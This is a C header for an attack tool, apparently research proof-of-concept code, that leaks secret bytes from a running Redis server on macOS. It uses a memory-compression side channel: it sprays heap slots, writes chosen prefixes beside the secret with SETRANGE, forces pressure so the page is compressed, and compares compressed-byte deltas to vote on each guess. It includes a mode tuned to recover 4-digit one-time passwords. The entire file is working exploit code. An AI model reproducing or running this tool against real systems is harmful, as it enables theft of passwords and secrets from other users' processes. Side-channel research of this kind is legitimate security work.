#ifndef ATTACK_REDIS_ORACLE_H
#define ATTACK_REDIS_ORACLE_H

#include <assert.h>
#include <errno.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <sys/types.h>
#include <unistd.h>
#include <libproc.h>
#include <sys/proc_info.h>

#include <hiredis/hiredis.h>
#include "wkdm/wkdm.h"
#include "common.h"
#include "pressure.h"
#include "redis_layout.h"

/* xzone bin-192 layout. */
#define SLOTS_PER_CHUNK   73          /* 16384 / 224 bytes per slot */
#define FILLER_VALUE_LEN  192         /* SDS value length = Redis bin class */
/* Pre-spray size: enough to exhaust free slots so alloc_probe activates
 * a fresh chunk. Override via WKDM_PRE_SPRAY (default 2000 chunks). */
static inline int pre_spray_count(void) {
  const char *s = getenv("WKDM_PRE_SPRAY");
  return s ? atoi(s) : (2000 * SLOTS_PER_CHUNK);
}
#define PRE_SPRAY_COUNT   pre_spray_count()
static inline int post_spray_count(void) {
  const char *s = getenv("WKDM_POST_SPRAY");
  return s ? atoi(s) : (SLOTS_PER_CHUNK - 3);
}
#define POST_SPRAY_COUNT  post_spray_count()

/* Redis SDS value length and usable probe-word span. */
#define REDIS_MAX_PREFIX_W  47    /* slot words 1..47 fully attacker-controlled */

/* SETRANGE always writes this many words at value[29..188] so no stale
 * bytes from a previous call survive. Must match CAL_SEND_LEN. */
#define ATTACK_SEND_LEN     40

/* Set by redis_enter_lowpage_mode: tracks whether the attacker connection
 * is in CLIENT REPLY OFF state, so redis_send_prefix_key can skip the
 * per-call CLIENT REPLY SKIP once persistent OFF is active. */
static int g_redis_reply_off = 0;

/* Flip the attacker connection into a low-dirty-page mode. Send CLIENT
 * NO-TOUCH ON (suppresses LRU/LFU update on lookupKey* for reads and
 * writes in Redis >= 7.2) then CLIENT REPLY OFF (server suppresses all
 * replies until ON; saves the reply-buffer page dirty and lets us stop
 * sending CLIENT REPLY SKIP per hot-path iteration).
 *
 * Must be called AFTER any setup commands that require replies (AUTH,
 * PING pre-warm, explicit SETs that check return). After this, the
 * connection is fire-and-forget; do not issue redisCommand() on it. */
static inline int redis_enter_lowpage_mode(redisContext *rc) {
  redisReply *r = redisCommand(rc, "CLIENT NO-TOUCH ON");
  if (!r) return -1;
  int ok = (r->type == REDIS_REPLY_STATUS);
  freeReplyObject(r);
  if (!ok) return -1;

  if (redisAppendCommand(rc, "CLIENT REPLY OFF") != REDIS_OK) return -1;
  int done = 0;
  while (!done) {
    if (redisBufferWrite(rc, &done) != REDIS_OK) return -1;
  }
  g_redis_reply_off = 1;
  return 0;
}

/* Send prefix words to the given key, fire-and-forget.
 *
 * SETRANGE is the most compact wire encoding for writing 4N raw bytes
 * at a fixed offset; EVALSHA/FCALL/BITFIELD all lose on either wire size
 * or extra bookkeeping. Before redis_enter_lowpage_mode has been called
 * we prepend CLIENT REPLY SKIP per-call to suppress the reply without
 * a round-trip; after that, REPLY OFF is persistent and the SKIP is
 * unnecessary so we drop it. */
static inline int redis_send_prefix_key(redisContext *rc, const char *key,
                                        const uint32_t *words, uint16_t nwords) {
  if (nwords > REDIS_MAX_PREFIX_W) return -1;

  if (!g_redis_reply_off) {
    if (redisAppendCommand(rc, "CLIENT REPLY SKIP") != REDIS_OK) return -1;
  }

  uint16_t offset = (uint16_t)(189 - 4 * nwords);
  char offstr[16];
  int olen = snprintf(offstr, sizeof offstr, "%u", (unsigned)offset);

  const char *argv[4] = {"SETRANGE", key, offstr, (const char *)words};
  size_t argvlen[4] = {8, strlen(key), (size_t)olen, (size_t)nwords * sizeof(uint32_t)};

  if (redisAppendCommandArgv(rc, 4, argv, argvlen) != REDIS_OK) return -1;

  int done = 0;
  while (!done) {
    if (redisBufferWrite(rc, &done) != REDIS_OK) return -1;
  }
  return 0;
}
#include "solver.h"


/* Stage 1 multi-slot: 16 candidates per group test. */
#define ATTACK_MULTI_K 16

#define ATTACK_PRESSURE_MARGIN_MB 25
#define ATTACK_CHURN_WORKERS 2
#define ATTACK_ATTACKER_CORE_TAG 1
#define ATTACK_CHURN_CORE_TAG_BASE 2
/* Fraction of each worker region kept resident before cycling pages out. */
#define ATTACK_CHURN_WINDOW_PCT 93

/* Vote lead required for classify_prefix decision. Margin 3 = need 4
 * match votes with 4-vote lead over nomatch; robust to single-sample noise. */
#define ATTACK_CLASSIFY_MARGIN 3

/* classify_prefix return values */
#define CLASSIFY_UNKNOWN (-1)
#define CLASSIFY_NOMATCH 0
#define CLASSIFY_MATCH 1

#define ATTACK_STAGE1_PROBE_LOW_BITS 0x1u
/* Per-classification retry cap. 40 gives margin=3 enough samples. */
#define ATTACK_DEFAULT_RETRIES 40

/* Keep only single-probe-chunk compression events. Probe chunk
 * compresses to 300-700 B; zero pages ~64 B (< FLOOR); multi-page
 * batches ~7800+ B (> MAX). Both env-overridable. */
static inline int attack_delta_floor(void) {
  const char *s = getenv("WKDM_DELTA_FLOOR");
  return s ? atoi(s) : 100;
}
static inline int attack_delta_max(void) {
  const char *s = getenv("WKDM_DELTA_MAX");
  return s ? atoi(s) : 1024;
}
#define ATTACK_DELTA_FLOOR  attack_delta_floor()
#define ATTACK_DELTA_MAX    attack_delta_max()

static inline int attack_delta_tol(void) {
  return env_get_int("WKDM_DELTA_TOL", 28, 0, 64);
}

static inline uint64_t attack_meas_timeout_ns(void) {
  const char *s = getenv("WKDM_MEAS_TIMEOUT_MS");
  uint64_t ms = s ? (uint64_t)strtoull(s, NULL, 0) : 500ULL;
  if (ms == 0) ms = 1;
  return ms * 1000000ULL;
}
#define ATTACK_MEAS_TIMEOUT_NS attack_meas_timeout_ns()

typedef struct {
  redisContext *rc;                    /* redis connection for SETRANGE delivery */
  pid_t victim_pid;                    /* redis-server PID */
  const char *probe_key;               /* SDS key name for probe (for SETRANGE) */
  uint64_t magazine_addr;              /* probe magazine start (4 MB region) */
  int magazine_baseline_resident;      /* resident count before pressure evicts probe page */
  int magazine_drop_min;               /* required resident-page drop to accept an event */
  int numeric_otp;                     /* if 1: secret is 4 ASCII digits; constrain Stage 1+2 */
} attack_ctx_t;

/* Numeric-OTP optimization helpers. The 4-byte secret has each byte in
 * {'0'..'9'} = 0x30..0x39 (10000 possible values).
 *
 * upper22 = (b1>>2) | (b2<<6) | (b3<<14)   (bits 10..31 of secret)
 * group   = upper22 >> 4 = (b3<<10) | (b2<<2)  (since b1 top 2 bits are 0
 *           for ASCII digits, b1>>2 contributes only to upper22 bits 0..3)
 * lower9  = b0 | ((b1 & 1) << 8)             (bits 0..8 of secret) */
static inline int numeric_otp_groups(uint32_t *out, int max_n) {
  int n = 0;
  for (uint32_t b3 = 0x30; b3 <= 0x39; b3++) {
    for (uint32_t b2 = 0x30; b2 <= 0x39; b2++) {
      if (n < max_n) out[n++] = (b3 << 10) | (b2 << 2);
    }
  }
  return n;  /* 100 */
}
static inline int numeric_otp_lower9s(uint32_t *out, int max_n) {
  int n = 0;
  for (uint32_t b1_bit0 = 0; b1_bit0 < 2; b1_bit0++) {
    for (uint32_t b0 = 0x30; b0 <= 0x39; b0++) {
      if (n < max_n) out[n++] = b0 | (b1_bit0 << 8);
    }
  }
  return n;  /* 20 */
}

typedef struct {
  int candidates_tested;
  double calibration_s;   /* time in find_filler */
  double elapsed_s;       /* search time only, excludes calibration */
} attack_stats_t;

typedef struct {
  packet_counts_t counts;  /* filler composition; total_packets(&counts) = length in words */
  int hi;                  /* bit count at which chunks_hi crossed chunks_floor */
  int match_delta;
  int nomatch_delta;       /* match_delta == nomatch_delta - 64 by construction */
  int bucket;              /* filler bucket that produced this calibration; Stage 1/2
                              must rebuild fillers with this bucket so the scan matches
                              the anchors. OTP mode may rotate off the default bucket 7
                              in find_filler(); without this field the scan would use
                              the wrong bucket. */
} calibration_t;

typedef struct {
  int found;
  uint32_t recovered_upper;
  int recovered_bit9;
  attack_stats_t stats;
} stage1_result_t;

typedef struct {
  int found;
  uint32_t recovered_word;
  attack_stats_t stats;
  calibration_t calibration;
} stage2_result_t;

static inline int probe_page_compressed(const attack_ctx_t *ctx) {
  int now = region_resident_pages(ctx->victim_pid, ctx->magazine_addr);
  if (now < 0) return 0;
  return (ctx->magazine_baseline_resident - now) >= ctx->magazine_drop_min;
}

static inline int probe_page_drop_from(const attack_ctx_t *ctx, int baseline_resident,
                                       int drop_min, int floor_resident) {
  int now = region_resident_pages(ctx->victim_pid, ctx->magazine_addr);
  if (now < 0) return 0;
  if ((baseline_resident - now) < drop_min) return 0;
  if (floor_resident >= 0 && now > floor_resident) return 0;
  return 1;
}

/* Build the fixed-width SETRANGE body used by both calibration and
 * classification: [zero pad | filler | payload]. Keeping the non-zero
 * words right-aligned preserves the same 4-packet group boundaries in
 * both phases. */
static inline void build_oracle_send_buf(uint32_t *send_buf,
                                         const uint32_t *filler, int filler_words,
                                         const uint32_t *payload, int payload_words) {
  int prefix_len = filler_words + payload_words;
  assert(prefix_len <= ATTACK_SEND_LEN);

  memset(send_buf, 0, ATTACK_SEND_LEN * sizeof(uint32_t));
  int pad = ATTACK_SEND_LEN - prefix_len;
  if (filler_words > 0) {
    memcpy(send_buf + pad, filler, (size_t)filler_words * sizeof(uint32_t));
  }
  if (payload_words > 0) {
    memcpy(send_buf + pad + filler_words, payload,
           (size_t)payload_words * sizeof(uint32_t));
  }
  ((uint8_t *)send_buf)[0] = 0;
}

/* Send a prefix, wait for probe page to leave residency, return the
 * compressor-counter delta at that moment. Advances cb_prev on each
 * intervening non-probe compression so churn and probe events are
 * reported separately. Returns 0 on timeout. */
static inline int64_t send_and_measure(const attack_ctx_t* ctx, const uint32_t* prefix,
                                       int prefix_len, uint64_t timeout_ns) {
  uint64_t cb_prev = get_compressed_bytes();
  int warm_polls = env_get_int("WKDM_SEND_WARM_POLLS", 8, 0, 128);
  int warm_sleep_us = env_get_int("WKDM_SEND_WARM_SLEEP_US", 1000, 0, 1000000);
  int before = region_resident_pages(ctx->victim_pid, ctx->magazine_addr);
  int warmed;
  int call_drop_min;
  int floor_resident = -1;

  if (before < 0) before = ctx->magazine_baseline_resident;
  if (redis_send_prefix_key(ctx->rc, ctx->probe_key, prefix, (uint16_t)prefix_len) < 0) {
    return 0;
  }
  warmed = before;
  for (int i = 0; i < warm_polls; i++) {
    int cur = region_resident_pages(ctx->victim_pid, ctx->magazine_addr);
    if (cur > warmed) warmed = cur;
    if (warm_sleep_us > 0 && i + 1 < warm_polls) usleep((useconds_t)warm_sleep_us);
  }

  call_drop_min = ctx->magazine_drop_min > 0 ? ctx->magazine_drop_min : 1;
  if (warmed > before) {
    int warmed_delta = warmed - before;
    if (warmed_delta > call_drop_min) call_drop_min = warmed_delta;
    floor_resident = before;
  }

  uint64_t deadline = now_ns() + timeout_ns;

  while (now_ns() < deadline) {
    uint64_t cb_now = get_compressed_bytes();
    int64_t delta = (int64_t)(cb_now - cb_prev);
    if (delta != 0) {
      if (probe_page_drop_from(ctx,
                               warmed > before ? warmed : ctx->magazine_baseline_resident,
                               call_drop_min,
                               floor_resident) == 1 ||
          probe_page_compressed(ctx) == 1) {
        return delta;
      }
      cb_prev = cb_now;
    }
  }
  return 0;
}

static inline int classify_delta_vote(int64_t d, int match_delta, int nomatch_delta, int tol) {
  int64_t match_dist = llabs(d - (int64_t)match_delta);
  int64_t nomatch_dist = llabs(d - (int64_t)nomatch_delta);

  if (d >= (int64_t)match_delta - tol && d <= (int64_t)match_delta + tol &&
      match_dist <= nomatch_dist) {
    return CLASSIFY_MATCH;
  }
  if (d >= (int64_t)nomatch_delta - tol && d <= (int64_t)nomatch_delta + tol &&
      nomatch_dist < match_dist) {
    return CLASSIFY_NOMATCH;
  }
  return CLASSIFY_UNKNOWN;
}

/* Return the number of bounded-nearest match votes observed over retries. */
static inline int classify_prefix_count(const attack_ctx_t* ctx, const uint32_t* filler,
                                        int filler_words, const uint32_t* payload, int payload_words,
                                        int retries, int match_delta, int nomatch_delta) {
  uint32_t send_buf[ATTACK_SEND_LEN];
  build_oracle_send_buf(send_buf, filler, filler_words, payload, payload_words);

  int match_votes = 0;
  int tol = attack_delta_tol();
  int floor = ATTACK_DELTA_FLOOR;
  int ceil = ATTACK_DELTA_MAX;
  int valid = 0;
  int max_attempts = retries * 4;
  for (int r = 0; r < max_attempts && valid < retries; r++) {
    int64_t d = send_and_measure(ctx, send_buf, ATTACK_SEND_LEN, ATTACK_MEAS_TIMEOUT_NS);
    if (d <= 0 || d < floor || d > ceil) continue;  /* dirty/multi-batch */
    valid++;
    if (classify_delta_vote(d, match_delta, nomatch_delta, tol) == CLASSIFY_MATCH) {
      match_votes++;
    }
  }
  return match_votes;
}

/* Vote-based classification: assign a vote to the nearest anchor only if
 * the sample falls within a bounded tolerance band around that anchor;
 * other samples abstain as noise. Early-exit when vote lead >=
 * decision_margin + 1. */
static inline int classify_prefix(const attack_ctx_t* ctx, const uint32_t* filler,
                                  int filler_words, const uint32_t* payload, int payload_words,
                                  int retries, int match_delta, int nomatch_delta,
                                  int decision_margin) {
  /* Full-width SETRANGE; use the same right-aligned layout as calibration
   * so packet grouping and command overhead stay identical. */
  uint32_t send_buf[ATTACK_SEND_LEN];
  build_oracle_send_buf(send_buf, filler, filler_words, payload, payload_words);

  int match_votes = 0, nomatch_votes = 0;
  int required_lead = decision_margin + (decision_margin == 0);
  int tol = attack_delta_tol();
  int result = CLASSIFY_UNKNOWN;
  int log_deltas = env_get_int("WKDM_LOG_CLASSIFY_DELTAS", 0, 0, 1);
  int log_limit = env_get_int("WKDM_LOG_CLASSIFY_DELTAS_MAX", 16, 1, 64);
  int log_always = env_get_int("WKDM_LOG_CLASSIFY_DELTAS_ALL", 0, 0, 1);
  static int logged_delta_samples = 0;
  int collect_deltas = log_deltas && (log_always || !logged_delta_samples);
  int64_t delta_samples[64];
  int delta_count = 0;
  int floor = ATTACK_DELTA_FLOOR;
  int ceil = ATTACK_DELTA_MAX;
  int valid = 0;
  int max_attempts = retries * 4;
  for (int r = 0; r < max_attempts && valid < retries; r++) {
    int64_t d = send_and_measure(ctx, send_buf, ATTACK_SEND_LEN, ATTACK_MEAS_TIMEOUT_NS);
    if (d <= 0 || d < floor || d > ceil) continue;  /* dirty/multi-batch event */
    valid++;
    if (collect_deltas && delta_count < log_limit) delta_samples[delta_count++] = d;

    int vote = classify_delta_vote(d, match_delta, nomatch_delta, tol);
    if (vote == CLASSIFY_MATCH) match_votes++;
    else if (vote == CLASSIFY_NOMATCH) nomatch_votes++;

    if (match_votes >= nomatch_votes + required_lead) {
      result = CLASSIFY_MATCH;
      break;
    }
    if (nomatch_votes >= match_votes + required_lead) {
      result = CLASSIFY_NOMATCH;
      break;
    }
  }

  if (collect_deltas) {
    char sample_buf[512];
    int off = 0;
    for (int i = 0; i < delta_count && off < (int)sizeof(sample_buf); i++) {
      off += snprintf(sample_buf + off, sizeof(sample_buf) - (size_t)off,
                      "%s%lld", i == 0 ? "" : ",", (long long)delta_samples[i]);
      if (off >= (int)sizeof(sample_buf)) break;
    }
    sample_buf[sizeof(sample_buf) - 1] = '\0';
    LOG_INFO("classify_prefix delta samples: retries=%d tol=%d match=%d nomatch=%d samples=[%s] votes=%d/%d result=%d\n",
             retries, tol, match_delta, nomatch_delta, sample_buf,
             match_votes, nomatch_votes, result);
    logged_delta_samples = 1;
  }

  return result;
}

/* Stages */
int stage1_calibration_probe(const attack_ctx_t* ctx, calibration_t* cal_out);
int run_stage1(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t scan_lo_upper22,
               uint32_t scan_hi_upper22, stage1_result_t* result);
int run_stage2(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t recovered_upper,
               int recovered_bit9, const calibration_t* shared_cal, stage2_result_t* result);

#endif /* ATTACK_REDIS_ORACLE_H */
